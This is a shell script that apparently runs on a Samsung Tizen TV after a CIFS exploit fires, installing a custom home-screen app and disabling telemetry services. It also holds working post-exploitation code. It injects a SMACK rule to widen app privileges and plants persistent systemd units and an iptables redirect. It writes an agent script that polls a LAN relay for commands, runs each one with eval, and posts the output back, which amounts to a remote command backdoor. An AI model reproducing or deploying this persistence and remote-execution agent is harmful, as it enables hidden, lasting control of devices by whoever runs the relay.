#!/bin/sh
# Glass Home TV â€” boot persistence + CSFS interceptor + agent
# Runs on CIFS exploit trigger (auto on boot via saved SMB credentials)
# TV: Samsung UA75TU8000WXXY, Tizen 5.5, IP 192.168.0.122
# PC: 192.168.0.169, relay on port 18080
BASE=http://192.168.0.139:18080
APPDIR=/opt/usr/apps/GlassHome1/res/wgt
STAGING=/home/owner/share/tmp/sdk_tools
STATUS=""

report() {
    /usr/bin/curl -s -X POST --max-time 5 "$BASE/output" --data-binary "$STATUS" 2>/dev/null
}

# Kill any previous instances from a prior CIFS trigger this boot
kill $(cat /tmp/.agent_pid 2>/dev/null) 2>/dev/null
kill $(cat /tmp/.interceptor_pid 2>/dev/null) 2>/dev/null
systemctl stop glasshome-agent.service 2>/dev/null
systemctl stop glasshome-interceptor.service 2>/dev/null
rm -f /opt/glasshome-agent.sh /opt/glasshome_boot.sh /opt/debloat.sh 2>/dev/null

# --- Glass Home as first screen ---
vconftool set -f -t string db/first_screen/type GlassHome1.GlassHome 2>/dev/null
vconftool set -f -t int db/menu/smart_hub/ontvsetting/auto_start 1 2>/dev/null
vconftool set -f -t bool db/menu/autorun_tv_plus 0 2>/dev/null
vconftool set -f -t bool db/si_service/voice_recog_enable 0 2>/dev/null
vconftool set -f -t bool db/multi-assistant/prelaunch_mode 0 2>/dev/null

# --- Home key: keep CSFS as handler (it has keygrab privilege, Glass Home can't) ---
sqlite3 -cmd ".timeout 3000" /opt/dbspace/.app-context.db "DELETE FROM key_filter WHERE key='XF86Home';" 2>/dev/null
sqlite3 -cmd ".timeout 3000" /opt/dbspace/.app-context.db "INSERT OR REPLACE INTO key_filter (appid, key, longpress, override, on_selector, request, target_selector, args) VALUES ('com.samsung.tv.csfs', 'XF86Home', '', '', '', 'launch', 'package:com.samsung.tv.csfs', 'entry_point:smarthub_key');" 2>/dev/null

# --- Persistence: GlassHome1.Photos auto-starts on boot via app-boot-manager ---
# The Photos service (server.js) spawns the interceptor if no systemd service is running.
# This survives reboots without CIFS because the DB entry persists on /opt.
sqlite3 -cmd ".timeout 3000" /opt/dbspace/.pkgmgr_parser.db "UPDATE package_app_info SET app_onboot='true' WHERE app_id='GlassHome1.Photos';" 2>/dev/null

# --- SMACK rule: let GlassHome1 read CSFS proc entries for interceptor ---
echo 'User::Pkg::GlassHome1 User::Pkg::com.samsung.tv.csfs rwxat' > /sys/fs/smackfs/load2 2>/dev/null

# --- Permanent debloat sentinels (survive reboot on /opt) ---
mkdir -p /opt/usr/share/systemd/system 2>/dev/null
for s in pisa-service canalysis-daemon com.samsung.tv.ghdaemon com.samsung.tv.ondevice-voice happycast-service org.tizen.voice-app samsunghealth-service-tv slive-provider-daemon hdmicec-service; do
    touch "/opt/usr/share/systemd/system/$s" 2>/dev/null
done
mkdir -p /opt/etc 2>/dev/null
touch /opt/etc/disable_dlogutil 2>/dev/null

# --- iptables DNAT: redirect PC relay traffic to Frameo relay ---
# The saved CIFS password curls 192.168.0.169:18080 (PC). This redirects it to
# the Frameo relay at 192.168.0.139:18080 so CIFS boot works without the PC.
iptables -t nat -C OUTPUT -d 192.168.0.169 -p tcp --dport 18080 -j DNAT --to-destination 192.168.0.139:18080 2>/dev/null || \
iptables -t nat -A OUTPUT -d 192.168.0.169 -p tcp --dport 18080 -j DNAT --to-destination 192.168.0.139:18080 2>/dev/null

# --- Persistent iptables redirect (survives reboot on /opt) ---
cat > /opt/usr/share/systemd/system/glasshome-iptables.service << 'IPTEOF'
[Unit]
Description=Glass Home iptables DNAT redirect
Before=org.tizen.remotepc.service
After=network-pre.target

[Service]
Type=oneshot
RemainAfterExit=yes
ExecStart=/usr/sbin/iptables -t nat -A OUTPUT -d 192.168.0.169 -p tcp --dport 18080 -j DNAT --to-destination 192.168.0.139:18080

[Install]
WantedBy=multi-user.target
IPTEOF

# --- Persistent SMACK rule loader (survives reboot on /opt, no CIFS needed) ---
# This service loads the SMACK rule that lets GlassHome's Node.js interceptor
# read CSFS /proc entries and send signals. If systemd reads from /opt/usr/share,
# this fires on EVERY boot â€” the Node.js interceptor works without CIFS.
cat > /opt/usr/share/systemd/system/glasshome-smack.service << 'SMACKEOF'
[Unit]
Description=Glass Home SMACK rule loader
After=multi-user.target

[Service]
Type=oneshot
RemainAfterExit=yes
ExecStart=/bin/sh -c "echo 'User::Pkg::GlassHome1 User::Pkg::com.samsung.tv.csfs rwxat' > /sys/fs/smackfs/load2 2>/dev/null"

[Install]
WantedBy=multi-user.target
SMACKEOF

cat > /opt/usr/share/systemd/system/glasshome-interceptor.service << 'INTEOF'
[Unit]
Description=Glass Home CSFS Interceptor
After=multi-user.target glasshome-smack.service

[Service]
Type=simple
OOMScoreAdjust=-500
ExecStart=/bin/sh -c "cat /opt/glasshome_interceptor.sh | /bin/sh"
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
INTEOF

cat > /opt/usr/share/systemd/system/glasshome-agent.service << 'AGTEOF'
[Unit]
Description=Glass Home Agent
After=network-online.target glasshome-smack.service

[Service]
Type=simple
OOMScoreAdjust=-500
ExecStart=/bin/sh -c "cat /opt/glasshome_agent.sh | /bin/sh"
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
AGTEOF

# Enable persistent services and create manual symlinks as fallback
systemctl daemon-reload 2>/dev/null
systemctl enable glasshome-iptables.service glasshome-smack.service glasshome-interceptor.service glasshome-agent.service 2>/dev/null
# Manual symlinks in case systemctl enable doesn't write to /opt
mkdir -p /opt/usr/share/systemd/system/multi-user.target.wants 2>/dev/null
ln -sf /opt/usr/share/systemd/system/glasshome-iptables.service /opt/usr/share/systemd/system/multi-user.target.wants/ 2>/dev/null
ln -sf /opt/usr/share/systemd/system/glasshome-smack.service /opt/usr/share/systemd/system/multi-user.target.wants/ 2>/dev/null
ln -sf /opt/usr/share/systemd/system/glasshome-interceptor.service /opt/usr/share/systemd/system/multi-user.target.wants/ 2>/dev/null
ln -sf /opt/usr/share/systemd/system/glasshome-agent.service /opt/usr/share/systemd/system/multi-user.target.wants/ 2>/dev/null
systemctl start glasshome-smack.service 2>/dev/null

# --- Disable HDMI-CEC auto-switching (prevents HDMI taking over Glass Home) ---
systemctl mask --runtime hdmicec-service.service 2>/dev/null
systemctl stop hdmicec-service.service 2>/dev/null

# --- Runtime masks (no sentinel support, re-applied each boot) ---
RUNTIME_MASKS="acr.service acr.path contents-recognition-service.service data-service.service org.tizen.tv.sp-kpi.service kpi-logging.service abnormal_user_behavior.service vision-data-recognition-service.service media-analytics-service.service"
systemctl mask --runtime $RUNTIME_MASKS 2>/dev/null
systemctl stop $RUNTIME_MASKS 2>/dev/null

# --- Deploy staged files only if explicitly requested via .deploy_override ---
DEPLOYED=""
if [ -f "$STAGING/.deploy_override" ]; then
    for f in config.js config.xml home.js platform.js; do
        if [ -f "$STAGING/$f" ]; then
            dest="$APPDIR/$f"
            [ "$f" != "config.xml" ] && dest="$APPDIR/js/$f"
            cp "$STAGING/$f" "$dest" 2>/dev/null && DEPLOYED="$DEPLOYED $f"
        fi
    done
    rm -f "$STAGING/.deploy_override" 2>/dev/null
fi

# If config was deployed, restart Glass Home to pick up changes
if [ -n "$DEPLOYED" ]; then
    app_launcher -k GlassHome1.GlassHome 2>/dev/null
    sleep 1
    app_launcher -s GlassHome1.GlassHome 2>/dev/null
    STATUS="DEPLOYED:$DEPLOYED "
fi

# --- Write interceptor script to /opt (persists across reboots) ---
: > /opt/glasshome_interceptor.sh
for line in \
  '#!/bin/sh' \
  'LAST_HOME=0' \
  'HOME_SEQ=0' \
  'while true; do' \
  '  if [ -f /opt/usr/home/owner/apps_rw/GlassHome1/data/glasshome/allow-csfs.txt ]; then' \
  '    NOW_S=$(date +%s)' \
  '    ALLOW_S=$(cat /opt/usr/home/owner/apps_rw/GlassHome1/data/glasshome/allow-csfs.txt 2>/dev/null)' \
  '    [ -n "$ALLOW_S" ] && [ $((NOW_S - ALLOW_S)) -gt 15 ] && rm -f /opt/usr/home/owner/apps_rw/GlassHome1/data/glasshome/allow-csfs.txt 2>/dev/null' \
  '  fi' \
  '  pid=""' \
  '  for p in $(pgrep -f csfs.dll 2>/dev/null); do pid=$p; break; done' \
  '  if [ -n "$pid" ]; then' \
  '    if [ -f /opt/usr/home/owner/apps_rw/GlassHome1/data/glasshome/allow-csfs.txt ]; then' \
  '      while kill -0 $pid 2>/dev/null; do sleep 0.5; done' \
  '      rm -f /opt/usr/home/owner/apps_rw/GlassHome1/data/glasshome/allow-csfs.txt 2>/dev/null' \
  '    elif tr "\0" " " < /proc/$pid/cmdline 2>/dev/null | grep -q "source_key"; then' \
  '      while kill -0 $pid 2>/dev/null; do sleep 0.5; done' \
  '    else' \
  '      kill -9 $pid 2>/dev/null; killall -9 csfs.dll 2>/dev/null' \
  '      UP_CS=$(awk '\''{printf "%d", $1*100}'\'' /proc/uptime 2>/dev/null)' \
  '      NOW_S=$(date +%s)' \
  '      if [ -z "$UP_CS" ]; then PREV_H=$LAST_HOME; DIFF=$((NOW_S - LAST_HOME)); LAST_HOME=$NOW_S; MODE=band; [ "$PREV_H" -gt 0 ] && [ "$DIFF" -le 1 ] && { MODE=full; LAST_HOME=0; }' \
  '      else PREV_H=$LAST_HOME; DIFF=$((UP_CS - LAST_HOME)); LAST_HOME=$UP_CS; MODE=band; [ "$PREV_H" -gt 0 ] && [ "$DIFF" -le 150 ] && { MODE=full; LAST_HOME=0; }; fi' \
  '      HOME_SEQ=$((HOME_SEQ + 1))' \
  '      HP_DIR=/opt/usr/home/owner/apps_rw/GlassHome1/data/glasshome; TOK="$$:$HOME_SEQ"' \
  '      printf "%s %s %s\n" "$TOK" "$NOW_S" "$MODE" > "$HP_DIR/home-press.tmp" 2>/dev/null && chmod 644 "$HP_DIR/home-press.tmp" 2>/dev/null; chsmack -a "_" "$HP_DIR/home-press.tmp" 2>/dev/null; mv -f "$HP_DIR/home-press.tmp" "$HP_DIR/home-press.txt" 2>/dev/null' \
  '      SYNC_KEY=$(cat /opt/usr/apps/GlassHome1/res/wgt/service/sync-key.txt 2>/dev/null)' \
  '      /usr/bin/curl -s -X POST -H "X-GH-Sync: $SYNC_KEY" --connect-timeout 1 --max-time 1 "http://127.0.0.1:8090/sync/home-press?mode=$MODE&token=$TOK" >/dev/null 2>&1' \
  '      (app_launcher -e GlassHome1.GlassHome >/dev/null 2>&1 || app_launcher -s GlassHome1.GlassHome >/dev/null 2>&1) &' \
  '      sleep 0.35' \
  '    fi' \
  '  fi' \
  '  sleep 0.25' \
  'done'
do
  printf '%s\n' "$line" >> /opt/glasshome_interceptor.sh
done

# --- Write agent script to /opt ---
: > /opt/glasshome_agent.sh
printf '%s\n' '#!/bin/sh' "BASE=$BASE" >> /opt/glasshome_agent.sh
for line in \
  'while true; do' \
  '  cmd=$(/usr/bin/curl -s --connect-timeout 3 --max-time 5 "$BASE/cmd" 2>/dev/null)' \
  '  if [ -n "$cmd" ]; then' \
  '    ( eval "$cmd" </dev/null > /tmp/.agent_out 2>&1 ) &' \
  '    cpid=$!' \
  '    w=0' \
  '    while kill -0 $cpid 2>/dev/null && [ $w -lt 125 ]; do sleep 0.2; w=$((w + 1)); done' \
  '    if kill -0 $cpid 2>/dev/null; then kill -9 $cpid 2>/dev/null; printf "\n[agent: command timed out after 25s]\n" >> /tmp/.agent_out; fi' \
  '    wait $cpid 2>/dev/null' \
  '    /usr/bin/curl -s -X POST --max-time 10 "$BASE/output" --data-binary @/tmp/.agent_out 2>/dev/null' \
  '  fi' \
  '  sleep 1' \
  'done'
do
  printf '%s\n' "$line" >> /opt/glasshome_agent.sh
done

# --- Systemd units (in /run tmpfs, recreated each boot) ---
echo '[Unit]' > /run/systemd/system/glasshome-interceptor.service
echo 'Description=Glass Home CSFS Interceptor' >> /run/systemd/system/glasshome-interceptor.service
echo 'After=multi-user.target' >> /run/systemd/system/glasshome-interceptor.service
echo '[Service]' >> /run/systemd/system/glasshome-interceptor.service
echo 'Type=simple' >> /run/systemd/system/glasshome-interceptor.service
echo 'OOMScoreAdjust=-500' >> /run/systemd/system/glasshome-interceptor.service
echo 'ExecStart=/bin/sh -c "cat /opt/glasshome_interceptor.sh | /bin/sh"' >> /run/systemd/system/glasshome-interceptor.service
echo 'Restart=always' >> /run/systemd/system/glasshome-interceptor.service
echo 'RestartSec=5' >> /run/systemd/system/glasshome-interceptor.service

echo '[Unit]' > /run/systemd/system/glasshome-agent.service
echo 'Description=Glass Home Agent' >> /run/systemd/system/glasshome-agent.service
echo 'After=network-online.target' >> /run/systemd/system/glasshome-agent.service
echo '[Service]' >> /run/systemd/system/glasshome-agent.service
echo 'Type=simple' >> /run/systemd/system/glasshome-agent.service
echo 'OOMScoreAdjust=-500' >> /run/systemd/system/glasshome-agent.service
echo 'ExecStart=/bin/sh -c "cat /opt/glasshome_agent.sh | /bin/sh"' >> /run/systemd/system/glasshome-agent.service
echo 'Restart=always' >> /run/systemd/system/glasshome-agent.service
echo 'RestartSec=10' >> /run/systemd/system/glasshome-agent.service

systemctl daemon-reload 2>/dev/null
systemctl restart glasshome-interceptor.service 2>/dev/null
systemctl restart glasshome-agent.service 2>/dev/null

# Apply iptables DNAT redirect (PC relay URL â†’ Frameo relay) for future CIFS boots
iptables -t nat -C OUTPUT -d 192.168.0.169 -p tcp --dport 18080 -j DNAT --to-destination 192.168.0.139:18080 2>/dev/null || \
iptables -t nat -A OUTPUT -d 192.168.0.169 -p tcp --dport 18080 -j DNAT --to-destination 192.168.0.139:18080 2>/dev/null

# Wait a moment then verify services actually started
sleep 3
INT_STATUS=$(systemctl is-active glasshome-interceptor.service 2>/dev/null)
AGT_STATUS=$(systemctl is-active glasshome-agent.service 2>/dev/null)
# Check if persistent /opt services were enabled (will auto-start on non-CIFS boots)
SMACK_ENABLED=$(systemctl is-enabled glasshome-smack.service 2>/dev/null)
INT_ENABLED=$(systemctl is-enabled glasshome-interceptor.service 2>/dev/null)
AGT_ENABLED=$(systemctl is-enabled glasshome-agent.service 2>/dev/null)
STATUS="${STATUS}BOOT_OK $(date) INT:$INT_STATUS AGT:$AGT_STATUS PERSIST:smack=$SMACK_ENABLED,int=$INT_ENABLED,agt=$AGT_ENABLED"

report
